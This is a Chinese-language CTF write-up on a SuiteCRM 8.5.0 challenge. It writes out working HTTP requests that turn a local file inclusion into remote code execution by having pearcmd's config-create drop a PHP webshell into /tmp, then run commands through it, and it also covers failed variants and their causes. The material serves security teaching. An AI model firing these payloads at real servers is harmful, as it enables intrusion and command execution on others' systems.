---
date: 2026-12-08 17:10:00
slug: suitecrm-pearcmd-lfi
categories:
  - 文件包含
  - Web
  - RCE
---

# [DASCTF X GFCTF 2024｜四月开启第一局] SuiteCRM — Writeup

> **题目类型**：Web — 文件包含（LFI）+ pearcmd 写文件
> **题目地址**：`http://99bc04901a090862d0884936.http-ctf2.dasctf.com/`
> **Flag**：`CTF2{d61337e7-0c3b-4c4f-b240-e2a95cf5886a}`

---

## 题目概述

题目给的是 SuiteCRM **8.5.0** 和一组账号：

```text
suitecrm:suitecrm
```

登录进去是普通的 CRM 后台，功能很多，但没有直接能给 flag 的点。真正的入口在 legacy 的 `index.php`：**`/index.php//` 后面的路径会被当成 PHP 文件包含执行**。服务端是 PHP 7.4.11，Docker 镜像默认带 PEAR，`pearcmd.php` 固定在 `/usr/local/lib/php/`，于是可以用它自带的 `config-create` 往服务器写文件，把 LFI 变成 RCE。

这题属于 SuiteCRM 的老 LFI 问题（公开公告 CVE-2024-1644 是同一类，`7.14.2` 上被点名）；8.5.0 上实测这个包含点仍然可用。

---

## 解题过程

### Step 1：确认包含点存在

先试一个最普通的文件：

```http
GET /index.php//etc/passwd HTTP/1.1
```

返回 **404，空响应**。

判断：这不是“读出任意文件”的普通 LFI，`/etc/passwd` 这种非 PHP 文件不会被执行，入口只处理 `.php`。

再试 Docker 里固定存在的 pearcmd：

```http
GET /index.php//usr/local/lib/php/pearcmd.php HTTP/1.1
```

返回 **200**，页面里出现 PEAR 的配置说明，Network 里也能看到这次请求是 200（下图）。

![pearcmd.php 被包含后返回 200](../../assets/images/suitecrm-pearcmd-lfi/01-pearcmd-200.png)

判断：`/index.php//` 后面的 **PHP 文件会被包含执行**，包含点确认；`pearcmd.php` 路径固定，等于拿到了一个“能执行 PHP CLI 子命令”的入口。

> 这一步要把失败的 `/etc/passwd` 和成功的 `pearcmd.php` 放在一起看，才能确定“只吃 .php”。只用 `/etc/passwd` 判断，会误以为没有 LFI。

### Step 2：用 config-create 写 shell

`pearcmd.php` 支持 `config-create <根路径> <输出文件>`，会把一份 PEAR 配置写到指定文件。我们把 PHP 代码夹在参数里，让它原样落进 `/tmp/shell.php`：

```http
GET /index.php//usr/local/lib/php/pearcmd.php?+config-create+/&file=/usr/local/lib/php/pearcmd.php&/<?=system($_POST[0]);?>+/tmp/shell.php HTTP/1.1
Host: 99bc04901a090862d0884936.http-ctf2.dasctf.com
Connection: close
```

拆开看：

| 片段 | 作用 |
|---|---|
| `/index.php//usr/local/lib/php/pearcmd.php` | 包含点，把 pearcmd 执行起来 |
| `?+config-create+` | 第一个参数：pearcmd 的子命令 |
| `/&file=/usr/local/lib/php/pearcmd.php&/<?=system($_POST[0]);?>` | 第二个参数：配置根路径，PHP 标签夹在这里 |
| `+/tmp/shell.php` | 第三个参数：写到哪个文件 |

`+` 是 query string 里的空格，pearcmd 按它把参数切开；PHP 标签因此被原样写进 `/tmp/shell.php`。

**这里踩了两个坑：**

1. 一开始写的是 `<?php system($_POST[0]);?>`，请求直接 **400**。  
   原因：HTTP 请求行是 `GET <URL> HTTP/1.1`，用空格切三段，`<?php` 和 `system` 中间那个空格会把 URL 截断，服务器把后面的内容当成了 HTTP 版本号。  
   改用短标签 `<?=`，它后面不需要空白，请求行就干净了。

2. 试过用 `$IFS` 代替空格，写成 `<?php$IFSsystem(...)`。  
   请求能过，但写进文件的 `$IFS` 是字面量，包含时报 `Parse error: unexpected '$IFSsystem'`。  
   原因：`$IFS` 是 **shell** 的变量，只有交给 `/bin/sh` 执行命令时才会展开；这一步是 pearcmd 直接写文件、PHP 解析器读文件，中间没有 shell。

发完这条，返回 200，`/tmp/shell.php` 已经写好。

### Step 3：包含 shell，执行命令

用同一个包含点去读刚写的文件，并在 body 里传 `0`：

```http
POST /index.php//tmp/shell.php HTTP/1.1
Host: 99bc04901a090862d0884936.http-ctf2.dasctf.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 11

0=cat /flag
```

返回里就能看到：

```text
CTF2{d61337e7-0c3b-4c4f-b240-e2a95cf5886a}
```

输出会夹在 PEAR 配置文本中间，因为 `/tmp/shell.php` 被包含时，`<?=` 前后的内容当普通文本输出了。

**这一步又踩了两个坑：**

- 请求行写成 `GET`：`$_POST` 只从 POST 的 body 解析，GET 带了 body 也不会进 `$_POST`，shell 里 `system($_POST[0])` 拿到空串，报 `system(): Cannot execute a blank command`；
- `Content-Type` 拼成了 `application-f/x-www-form-urlencoded`：PHP 不认，body 同样不解析。

改成 `POST` + `application/x-www-form-urlencoded` 就正常了。

---

## 解题思路总结

```text
给版本 8.5.0 → 登录看后台（没有直接入口）
  → 试 /index.php//etc/passwd          404
  → 试 /index.php//…/pearcmd.php       200，确认包含点
  → pearcmd config-create 写 <?=…?> 到 /tmp/shell.php
  → 包含 /tmp/shell.php，POST 0=cat /flag
  → flag
```

### 漏洞原理

| 输入 | 发生什么 | 结果 |
|---|---|---|
| `/index.php//<绝对路径>.php` | legacy 入口把 PATH_INFO 当文件包含 | PHP 文件被执行 |
| `?+config-create+…` | pearcmd 按 `+` 切 argv | 执行 `config-create` |
| `<?php system(...)` | 请求行里的空格截断 URL | 400 Bad Request |
| `<?php$IFSsystem(...)` | `$IFS` 只在 shell 里展开 | PHP Parse error |
| `<?=system($_POST[0]);?>` | 短标签不需要空白 | 合法写入并执行 |
| `GET` + body | `$_POST` 不解析 | `Cannot execute a blank command` |

**一句话：包含点负责“能执行 PHP”，pearcmd 负责“能写文件”，两者接起来才是 RCE。**

### 关键知识点

| 知识点 | 说明 |
|---|---|
| 文件包含（LFI） | 用户可控路径进 `include`/`require`，`.php` 会被执行 |
| PATH_INFO 包含 | `/index.php//` 后面的路径被当作文件包含，是这题的入口 |
| pearcmd `config-create` | Docker 自带 PEAR，`config-create` 能把内容写进任意文件 |
| `<?=` vs `<?php` | `<?php` 后必须跟空白；短标签不需要，适合塞进 URL |
| `$IFS` 的边界 | 只在 shell 命令里展开；写文件、PHP 源码里就是普通字符 |
| `$_POST` 的解析条件 | 必须是 POST，且 Content-Type 为 `application/x-www-form-urlencoded` 或 `multipart/form-data` |
